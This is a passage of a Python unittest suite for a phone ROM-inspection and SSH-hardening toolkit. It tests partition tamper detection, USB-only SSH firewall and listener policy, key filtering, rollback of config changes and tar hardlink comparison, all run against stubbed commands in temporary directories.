    for env in ({'MOCK_HARDEN_READY':'1','MOCK_LIVE_EVIDENCE':'dt=OTHER'}, {'MOCK_HARDEN_READY':'1','MOCK_HASH_FAIL':'1'}):
     rc,out=self.interactive(self.install_args(),self.install_replies(),env)
     self.assertIn('security hardening not attempted',out);self.assertNotIn('payload=',self.commands())
 def test_hardening_apply_failure_never_commits(self):
    rc,out=self.interactive(self.install_args(),self.harden_replies(),{'MOCK_HARDEN_READY':'1','MOCK_HARDEN_FAIL':'apply'})
    self.assertEqual(rc,2,out);self.assertIn('hardening apply failed',out);self.assertNotIn('hardening commit ',self.commands())
    run=next((self.p/'state'/'bananarchy-toolkit').glob('run-*'));self.assertEqual((run/'security-hardening.status').read_text(),'pending\n')
 def test_hardening_expected_inventory_only(self):
    import post_review as pr
    baseline=self.p/'baseline';live=self.p/'live';baseline.write_text('/etc/init.d/test\n')
    live.write_text(baseline.read_text()+'/etc/init.d/bananarchy-usb-ssh-guard\n/etc/ssh/sshd_config.d/00-bananarchy-usb-only.conf\n')
    self.assertEqual(pr.inventory(baseline,live,True),0);self.assertEqual(pr.inventory(baseline,live),2)
    live.write_text(live.read_text()+'/etc/init.d/unknown\n');self.assertEqual(pr.inventory(baseline,live,True),2)
 def test_noncompact_partition_tamper(self):
    w=self.p/'parts';w.mkdir()
    from unittest.mock import patch
    with patch.dict(os.environ,self.env): ri.split(self.rom,w)
    with self.rom.open('r+b') as f:f.seek(2048*512+4096);f.write(b'changed')
    with self.assertRaisesRegex(ValueError,'Inspected partition mismatch'):ri.verify_partitions(self.rom,w)
 def test_startup_inventory(self):
    import post_review as pr
    baseline=self.p/'baseline'; live=self.p/'live'; baseline.write_text('/etc/ssh/ssh_config\n/usr/local/bin/test\n')
    live.write_text(baseline.read_text());self.assertEqual(pr.inventory(baseline,live),0)
    live.write_text(baseline.read_text()+'/etc/init.d/new\n');self.assertEqual(pr.inventory(baseline,live),2)
 def test_remote_backing_actual_shell(self):
    # Extract the exact shipped snippet, not a duplicate implementation.
    script=(BASE/'bananarchy-toolkit.sh').read_text().split("backing_script(){ cat <<'SH'\n",1)[1].split('\nSH\n',1)[0]
    mount=self.p/'mountinfo'; block=self.p/'block'; (block/'loop0/loop').mkdir(parents=True)
    back=block/'loop0/loop/backing_file';back.write_text('/dev/mmcblk0p39\n')
    mount.write_text('1 0 7:2 / / rw - ext4 /dev/loop0p2 rw\n2 1 7:1 / /boot rw - ext4 /dev/loop0p1 rw\n')
    def check():return subprocess.run(['sh','-c',script,'fixture',str(mount),str(block)],capture_output=True,text=True)
    self.assertEqual(check().returncode,0,check().stdout)
    back.write_text('/dev/mmcblk1p1\n');self.assertNotEqual(check().returncode,0)
    back.write_text('/dev/mmcblk0p39\n');mount.write_text(mount.read_text().replace('/dev/loop0p1','/dev/loop0p2'));self.assertNotEqual(check().returncode,0)
 def test_remote_health_actual_shell(self):
    script=(BASE/'bananarchy-toolkit.sh').read_text().split("kernel_script(){ cat <<'SH'\n",1)[1].split('\nSH\n',1)[0]
    d=self.bin/'dmesg';d.write_text('#!/bin/sh\nprintf "%s\\n" "$DMESG_FIXTURE"\n');d.chmod(0o755)
    for text,rc in [('normal boot',0),('modem crashed',2),('Oops: kernel failure',1)]:
        r=subprocess.run(['sh','-c',script],env={**self.env,'DMESG_FIXTURE':text},capture_output=True,text=True);self.assertEqual(r.returncode,rc,r.stdout+r.stderr)
 def test_privileged_wrapper_actual_shell(self):
    # Load the exact shipped functions without invoking main. The remote shim
    # syntax-checks and executes the exact outer command under POSIX sh.
    toolkit=BASE/'bananarchy-toolkit.sh'
    driver=r"""
source <(sed '$d' "$0")
remote(){
    [ "$#" = 1 ] || return 99
    sh -n -c "$1" || return 98
    sh -c "$1"
}
privileged "$(kernel_script)"
"""
    for name,body in {
        'id':'printf "%s\\n" "$FIXTURE_UID"',
        'sudo':'[ "$1" = -n ] || exit 97; shift; [ "$1" = sh ] || exit 96; exec "$@"',
        'dmesg':'printf "%s\\n" "$DMESG_FIXTURE"',
    }.items():
        p=self.bin/name;p.write_text('#!/bin/sh\n'+body+'\n');p.chmod(0o755)
    for uid in ('0','1000'):
        for text,rc,marker in [('normal boot',0,'BANANARCHY_KERNEL_STATUS=0'),('Oops: kernel failure',1,'BANANARCHY_KERNEL_STATUS=1'),('modem fatal crash',2,'REVIEW: kernel error patterns found')]:
            with self.subTest(uid=uid,text=text):
                r=subprocess.run(['bash','-c',driver,str(toolkit)],env={**self.env,'FIXTURE_UID':uid,'DMESG_FIXTURE':text},capture_output=True,text=True,timeout=10)
                self.assertEqual(r.returncode,rc,r.stdout+r.stderr);self.assertIn(marker,r.stdout)
    # Arbitrary quote-bearing fixed payload must survive byte-for-byte semantics.
    driver=driver.replace('privileged "$(kernel_script)"', 'privileged "$1"')
    payload="printf '%s\\n' \"it's a literal apostrophe\""
    r=subprocess.run(['bash','-c',driver,str(toolkit),payload],env={**self.env,'FIXTURE_UID':'1000'},capture_output=True,text=True,timeout=10)
    self.assertEqual(r.returncode,0,r.stderr);self.assertEqual(r.stdout,"it's a literal apostrophe\n")
 def test_remote_modem_actual_shell(self):
    script=(BASE/'bananarchy-toolkit.sh').read_text().split("modem_script(){ cat <<'SH'\n",1)[1].split('\nSH\n',1)[0]
    proc=self.p/'remoteproc'; modem=proc/'remoteproc0';modem.mkdir(parents=True);(modem/'name').write_text('modem\n');(modem/'state').write_text('running\n')
    mm=self.bin/'mmcli';mm.write_text("""#!/bin/sh
if [ "$1" = -i ]; then exit 0; fi
printf '%s\n' "modem.generic.state : $MODEM_STATE" "modem.3gpp.registration-state : $REG_STATE" "modem.generic.sim : /org/freedesktop/ModemManager1/SIM/0" "modem.generic.unlock-required : none"
""");mm.chmod(0o755)
    for state,reg,rc in [('registered','home',0),('enabled','idle',2),('failed','unknown',1)]:
        r=subprocess.run(['sh','-c',script,'fixture',str(proc)],env={**self.env,'MODEM_STATE':state,'REG_STATE':reg},capture_output=True,text=True);self.assertEqual(r.returncode,rc,r.stdout+r.stderr)
    (modem/'state').write_text('crashed\n');r=subprocess.run(['sh','-c',script,'fixture',str(proc)],env={**self.env,'MODEM_STATE':'registered','REG_STATE':'home'},capture_output=True,text=True);self.assertEqual(r.returncode,1,r.stdout+r.stderr)
 def test_resize_changed_tree_rejected(self):
    large=self.p/'large.img';image(large,300);work=self.p/'resize';work.mkdir();bad=self.p/'bad.tar';tar(bad,{'etc/init.d/changed':b'changed'})
    r=subprocess.run([sys.executable,str(BASE/'rom_inspect.py'),'prepare',str(large),str(work),str(304*M),ri.digest(large)],env={**self.env,'MOCK_FORCE':'1','MOCK_BAD_TREE':str(bad)},capture_output=True,text=True,timeout=180)
    self.assertNotEqual(r.returncode,0,r.stdout);self.assertIn('Filesystem tree content/metadata changed',r.stdout);self.assertFalse((work/'flash-path').exists())
 def test_mock_resize_and_content_check(self):
    large=self.p/'large.img'; image(large,300); original=ri.digest(large); work=self.p/'resize';work.mkdir()
    r=subprocess.run([sys.executable,str(BASE/'rom_inspect.py'),'prepare',str(large),str(work),str(305*M),original],env={**self.env,'MOCK_FORCE':'1'},stdout=subprocess.PIPE,stderr=subprocess.STDOUT,text=True,timeout=180)
    # 305 MiB includes 5 MiB boot/padding and 32 MiB slack; target root is 268 MiB; input is 305 MiB exactly, so force a smaller cap instead below.
    self.assertEqual(r.returncode,0,r.stdout)
    work2=self.p/'resize2';work2.mkdir()
    r=subprocess.run([sys.executable,str(BASE/'rom_inspect.py'),'prepare',str(large),str(work2),str(304*M),original],env={**self.env,'MOCK_FORCE':'1'},stdout=subprocess.PIPE,stderr=subprocess.STDOUT,text=True,timeout=180)
    self.assertEqual(r.returncode,0,r.stdout); self.assertIn('tree comparison passed',r.stdout);self.assertIn('retrying forced resize',r.stdout);self.assertLessEqual((work2/'compact.img').stat().st_size,304*M);self.assertEqual(ri.digest(large),original)

class SecurityPolicyTests(unittest.TestCase):
 """Execute phone policy functions in an isolated tree; no real root/network writes."""
 def setUp(self):
    self.tmp=tempfile.TemporaryDirectory(); self.p=pathlib.Path(self.tmp.name); self.root=self.p/'phone'; self.root.mkdir(); self.bin=self.p/'bin';self.bin.mkdir()
    self.back=self.root/'root/bananarchy-usb-ssh-backup';self.back.mkdir(parents=True)
    for path in ('etc/ssh/sshd_config.d','etc/init.d','etc/conf.d','etc/skel/.ssh','root/.ssh','home/user/.ssh','proc/device-tree','etc/runlevels/default'):
        (self.root/path).mkdir(parents=True,exist_ok=True)
    self.env={**os.environ,'PATH':str(self.bin)+':'+os.environ['PATH'],'FIXROOT':str(self.root),'FIXBACK':str(self.back)}
    self.script=(BASE/'security-hardening.sh').read_text().rsplit('main "$@"',1)[0]+'\nR=$FIXROOT\nBACK=$FIXBACK\n'
 def tearDown(self):self.tmp.cleanup()
 def stub(self,name,body):
    p=self.bin/name;p.write_text('#!/bin/sh\n'+body+'\n');p.chmod(0o755)
 def runsh(self,body):
    return subprocess.run(['sh','-c',self.script+body],env=self.env,capture_output=True,text=True,timeout=10)
 def test_usb_connection_and_serial_gate(self):
    self.stub('ip',"case \"$*\" in *'addr show dev usb0'*) echo '2: usb0 inet 172.16.42.1/24';; *'route get 172.16.42.2'*) echo '172.16.42.2 dev usb0';; *) exit 1;; esac")
    (self.root/'proc/device-tree/serial-number').write_bytes(b'BOOT123\x00')
    (self.root/'proc/cmdline').write_text('quiet androidboot.serialno=BOOT123')
    self.assertEqual(self.runsh("require_usb '172.16.42.2 40000 172.16.42.1 22' && require_serial BOOT123").returncode,0)
    for addr in ('192.168.0.2 40000 172.16.42.1 22','172.16.42.2 40000 172.16.42.1 2222','172.16.42.2 40000 192.168.0.1 22'):
        self.assertNotEqual(self.runsh("require_usb '"+addr+"'").returncode,0)
    (self.root/'proc/cmdline').write_text('androidboot.serialno=OTHER')
    self.assertNotEqual(self.runsh('require_serial BOOT123').returncode,0)
 def test_key_removal_preserves_other_keys_and_is_repeatable(self):
    # Stub fingerprints, but execute the shipped filter against actual files.
    self.stub('ssh-keygen',"case $(cat \"$2\") in *KNOWNKEY*) echo '256 SHA256:eVy/VhaTIcVRXWqCYFOSsXfBOBC+RW+WNafJfw/OZng (ED25519)';; *USERKEY*) echo '256 SHA256:other (ED25519)';; *) exit 1;; esac")
    original='ssh-ed25519 USERKEY owner\nrestrict ssh-ed25519 KNOWNKEY changed-comment\n'
    paths=[self.root/p for p in ('etc/skel/.ssh/authorized_keys','root/.ssh/authorized_keys','home/user/.ssh/authorized_keys')]
    for p in paths:p.write_text(original);p.chmod(0o600)
    r=self.runsh('filter_keys && keys_clean && filter_keys && keys_clean');self.assertEqual(r.returncode,0,r.stdout+r.stderr)
    for p in paths:self.assertEqual(p.read_text(),'ssh-ed25519 USERKEY owner\n');self.assertEqual(p.stat().st_mode&0o777,0o600)
    paths[0].write_text('ssh-ed25519 BADKEY invalid\n')
    self.assertNotEqual(self.runsh('filter_keys').returncode,0)
    self.assertEqual(paths[0].read_text(),'ssh-ed25519 BADKEY invalid\n')
 def test_firewall_and_listener_policy(self):
    r=self.runsh('render_rules; render_drop; render_guard');self.assertEqual(r.returncode,0,r.stderr)
    for line in ('tcp dport 2222 drop','meta nfproto ipv6 tcp dport 22 drop','tcp dport 22 iifname != "usb0" drop','ip daddr != 172.16.42.1 tcp dport 22 drop','ListenAddress 172.16.42.1','PermitRootLogin no','DisableForwarding yes','before sshd bananarchy-sshd-debug'):
        self.assertIn(line,r.stdout)
    self.stub('ss','echo "$LISTENERS"')
    good='LISTEN 0 128 172.16.42.1:22 0.0.0.0:* users:(("sshd",pid=1,fd=3))'
    self.env['LISTENERS']=good;self.assertEqual(self.runsh('check_listeners').returncode,0)
    for extra in ('LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=1))','LISTEN 0 128 [::]:22 [::]:* users:(("sshd",pid=1))','LISTEN 0 128 172.16.42.1:2222 0.0.0.0:* users:(("sshd",pid=1))'):
        self.env['LISTENERS']=good+'\n'+extra;self.assertNotEqual(self.runsh('check_listeners').returncode,0)
 def test_backup_and_restore_original_files(self):
    original=self.root/'etc/conf.d/sshd'; original.write_text('original\n');original.chmod(0o640)
    key=self.root/'home/user/.ssh/authorized_keys';key.write_text('original key\n');key.chmod(0o600)
    r=self.runsh('backup_files && printf new > "$R$CONF" && printf new > "$R/home/user/.ssh/authorized_keys" && render_drop | write_file "$DROP" 644 && restore_files');self.assertEqual(r.returncode,0,r.stdout+r.stderr)
    self.assertEqual(original.read_text(),'original\n');self.assertEqual(original.stat().st_mode&0o777,0o640);self.assertEqual(key.read_text(),'original key\n')
    self.assertFalse((self.root/'etc/ssh/sshd_config.d/00-bananarchy-usb-only.conf').exists())
 def test_commit_requires_changed_password_record(self):
    shadow=self.root/'etc/shadow';shadow.write_text('user:old-fixture-hash:0:0:99999:7:::\n')
    (self.back/'state').write_text('pending\n')
    self.stub('passwd','exit 0')
    r=self.runsh('verify_policy(){ return 0; }; commit_policy');self.assertNotEqual(r.returncode,0,r.stdout+r.stderr)
    self.assertEqual((self.back/'state').read_text(),'pending\n')
    self.stub('passwd', 'echo "user:new-fixture-hash:0:0:99999:7:::" > "$FIXROOT/etc/shadow"')
    r=self.runsh('verify_policy(){ return 0; }; commit_policy');self.assertEqual(r.returncode,0,r.stdout+r.stderr)
    self.assertEqual((self.back/'state').read_text(),'committed\n');self.assertNotIn('fixture-hash',r.stdout+r.stderr)
    self.assertNotEqual(self.runsh('verify_policy(){ return 0; }; commit_policy').returncode,0)
 def test_pending_rollback_restores_config_and_stops_after_commit(self):
    old=self.root/'etc/conf.d/sshd';old.write_text('original\n')
    self.stub('rc-service','[ "$2" = start ]')
    self.stub('nft','exit 1')
    # Simulate daemon lifecycle; no actual process is signaled.
    lifecycle='main_listener(){ echo "4242 /usr/sbin/sshd.pam"; }; reload_main(){ return 0; }; select_binary(){ return 0; }; validate_main(){ return 0; }; '
    r=self.runsh(lifecycle+'backup_files && printf new > "$R$CONF" && set_state pending && rollback')
    self.assertEqual(r.returncode,0,r.stdout+r.stderr);self.assertEqual(old.read_text(),'original\n');self.assertEqual((self.back/'state').read_text(),'rolledback\n')
    r=self.runsh('printf committed > "$R$CONF" && set_state committed && rollback')
    self.assertEqual(r.returncode,0,r.stdout+r.stderr);self.assertEqual(old.read_text(),'committed')
 def test_active_pam_daemon_selection_and_ambiguity(self):
    self.stub('ss','printf "%s\\n" "$LISTENERS"')
    (self.root/'usr/sbin').mkdir(parents=True)
    for name in ('sshd','sshd.pam'):
        f=self.root/'usr/sbin'/name;f.write_text('#!/bin/sh\nexit 0\n');f.chmod(0o755)
    proc=self.root/'proc/4242';proc.mkdir();(proc/'exe').symlink_to('/usr/sbin/sshd.pam')
    (self.root/'etc/ssh/sshd_config').write_text('UsePAM yes\n')
    good='LISTEN 0 128 172.16.42.1:22 0.0.0.0:* users:(("sshd.pam",pid=4242,fd=3))'
    self.env['LISTENERS']=good
    r=self.runsh('select_binary && [ "$SSHD_BIN" = /usr/sbin/sshd.pam ] && validate_main');self.assertEqual(r.returncode,0,r.stdout+r.stderr)
    self.assertEqual(self.runsh('check_listeners').returncode,0)
    self.env['LISTENERS']=good+'\n'+good.replace('pid=4242','pid=4343')
    self.assertNotEqual(self.runsh('select_binary').returncode,0)
    self.env['LISTENERS']=good;(proc/'exe').unlink();(proc/'exe').symlink_to('/usr/sbin/sshd')
    self.assertNotEqual(self.runsh('select_binary').returncode,0)
 def test_debug_listener_requires_owned_socket_and_config(self):
    self.stub('ss','printf "%s\\n" "$LISTENERS"')
    proc=self.root/'proc/4243';proc.mkdir();(proc/'exe').symlink_to('/usr/sbin/sshd.pam')
    (proc/'cmdline').write_bytes(b'/usr/sbin/sshd.pam\x00-f\x00/etc/ssh/sshd_config_debug\x00')
    good='LISTEN 0 128 172.16.42.1:2222 0.0.0.0:* users:(("sshd.pam",pid=4243,fd=3))'
    self.env['LISTENERS']=good
    r=self.runsh('debug_listener');self.assertEqual(r.returncode,0,r.stderr);self.assertEqual(r.stdout.strip(),'4243')
    for listing in (good.replace('172.16.42.1','0.0.0.0'),good+'\n'+good.replace(':2222',':22'),good.replace('pid=4243','pid=1')):
        self.env['LISTENERS']=listing;self.assertNotEqual(self.runsh('debug_listener').returncode,0)
    self.env['LISTENERS']=good;(proc/'cmdline').write_bytes(b'/usr/sbin/sshd.pam\x00-f\x00/etc/ssh/sshd_config\x00')
    self.assertNotEqual(self.runsh('debug_listener').returncode,0)
 def test_copy_preserved_existing_destination(self):
    src=self.root/'etc/conf.d/sshd';dst=self.root/'etc/conf.d/copy'
    src.write_text('original\n');src.chmod(0o640);dst.write_text('old\n');dst.chmod(0o600)
    r=self.runsh('copy_preserved "$R/etc/conf.d/sshd" "$R/etc/conf.d/copy"');self.assertEqual(r.returncode,0,r.stdout+r.stderr)
    self.assertEqual(dst.read_bytes(),src.read_bytes());self.assertEqual(dst.stat().st_mode&0o777,0o640)
    self.assertEqual((dst.stat().st_uid,dst.stat().st_gid),(src.stat().st_uid,src.stat().st_gid))
 def test_unsafe_existing_symlink_rejected(self):
    link=self.root/'etc/conf.d/sshd';link.symlink_to(self.p/'outside')
    self.assertNotEqual(self.runsh('backup_files').returncode,0)
    self.assertFalse((self.p/'outside').exists())

class ArchiveTreeTests(unittest.TestCase):
 def setUp(self):
    self.t=tempfile.TemporaryDirectory(); self.addCleanup(self.t.cleanup); self.p=pathlib.Path(self.t.name)
 def archive(self,name,entries):
    path=self.p/name
    with tarfile.open(path,'w') as t:
        for member,kind,value,mode,uid,gid in entries:
            info=tarfile.TarInfo(member); info.mode=mode; info.uid=uid; info.gid=gid
            if kind==tarfile.REGTYPE:
                info.size=len(value); t.addfile(info,io.BytesIO(value))
            else:
                info.type=kind; info.linkname=value; t.addfile(info)
    return path
 def pair(self,reverse=False,data=b'gawk binary',mode=0o755,uid=0,gid=0):
    a,b='./usr/bin/gawk','./usr/bin/gawk-5.3.2'
    if reverse: a,b=b,a
    return [(a,tarfile.REGTYPE,data,mode,uid,gid),(b,tarfile.LNKTYPE,a,mode,uid,gid)]
 def test_reversed_hardlink_anchor(self):
    a=self.archive('a.tar',self.pair()); b=self.archive('b.tar',self.pair(True))
    self.assertEqual(ri.archive_tree(a),ri.archive_tree(b))
 def test_hardlink_content_and_metadata_changes(self):
    expected=ri.archive_tree(self.archive('a.tar',self.pair()))
    for change in ({'data':b'changed'}, {'mode':0o777}, {'uid':1000}, {'gid':1000}):
        with self.subTest(change=change):
            self.assertNotEqual(expected,ri.archive_tree(self.archive('b.tar',self.pair(True,**change))))
    changed=self.pair(True); n,k,v,m,u,g=changed[1]; changed[1]=(n,k,v,0o777,u,g)
    self.assertNotEqual(expected,ri.archive_tree(self.archive('b.tar',changed)))
 def test_hardlink_relationship_changes(self):
    a,b=self.pair(); third=('./usr/bin/other',tarfile.REGTYPE,a[2],a[3],a[4],a[5])
    expected=ri.archive_tree(self.archive('a.tar',[a,b,third]))
    independent=(b[0],tarfile.REGTYPE,a[2],b[3],b[4],b[5])
    reassigned=(b[0],tarfile.LNKTYPE,third[0],b[3],b[4],b[5])
    for entries in ([a,independent,third],[a,reassigned,third],[a,third]):
        self.assertNotEqual(expected,ri.archive_tree(self.archive('b.tar',entries)))
 def test_hardlink_chains_and_order(self):
    a,b=self.pair(); c=('./usr/bin/third',tarfile.LNKTYPE,b[0],b[3],b[4],b[5])
    direct=(c[0],c[1],a[0],c[3],c[4],c[5])
    self.assertEqual(ri.archive_tree(self.archive('a.tar',[a,b,direct])),ri.archive_tree(self.archive('b.tar',[c,b,a])))
 def test_malformed_hardlinks_rejected(self):
    a,b=self.pair(); cycle=(a[0],tarfile.LNKTYPE,b[0],a[3],a[4],a[5])
    for entries in ([b],[cycle,b],[(a[0],tarfile.SYMTYPE,'elsewhere',a[3],a[4],a[5]),b],[(a[0],tarfile.DIRTYPE,'',a[3],a[4],a[5]),b]):
        with self.subTest(entries=entries),self.assertRaisesRegex(ValueError,'tar hardlink'):
            ri.archive_tree(self.archive('bad.tar',entries))
 def test_symlink_targets_and_types_still_checked(self):
    a,b=self.pair(); link=('sym',tarfile.SYMTYPE,'usr/bin/gawk',0o777,0,0)
    expected=ri.archive_tree(self.archive('a.tar',[a,b,link]))
    for entry in [('sym',tarfile.SYMTYPE,'elsewhere',0o777,0,0),('sym',tarfile.REGTYPE,b'usr/bin/gawk',0o777,0,0)]:
        self.assertNotEqual(expected,ri.archive_tree(self.archive('b.tar',[a,b,entry])))

class RealFilesystemTests(unittest.TestCase):
 @unittest.skipUnless(all(shutil.which(x) for x in ('mkfs.ext4','e2fsck','resize2fs','guestfish')), 'real e2fsprogs/libguestfs unavailable')
 def test_real_resize_and_partition_bytes(self):
    # No device access: real ext4 files and real appliance, disposable working directory.
    with tempfile.TemporaryDirectory() as tmp:
        p=pathlib.Path(tmp); img=p/'real.img'; image(img,300)
        parts=ri.layout(img)
        for (start,count),label,dirname in zip(parts,('pmOS_boot','pmOS_root'),('boot-src','root-src')):
            fs=p/(label+'.fs'); fs.touch(); os.truncate(fs,count*512)
            source=p/dirname; source.mkdir(); (source/'marker').write_bytes(b'preserve me\n')
            subprocess.run(['mkfs.ext4','-F','-q','-L',label,'-d',str(source),str(fs)],check=True)
            with img.open('r+b') as out,fs.open('rb') as f:out.seek(start*512);ri.copy_n(f,out,count*512)
        before=ri.digest(img); work=p/'work';work.mkdir()
        result=ri.compact(img,work,304*M)
        self.assertEqual(result.name,'compact.img');self.assertLessEqual(result.stat().st_size,304*M)
        ri.verify_partitions(result,work);self.assertEqual(ri.digest(img),before)
        # The real shrink routine also checks the full exported tree before/after.

if __name__=='__main__':
 if os.geteuid()==0:sys.exit('Run tests as an ordinary user (the toolkit refuses root).')
 unittest.main(verbosity=2)
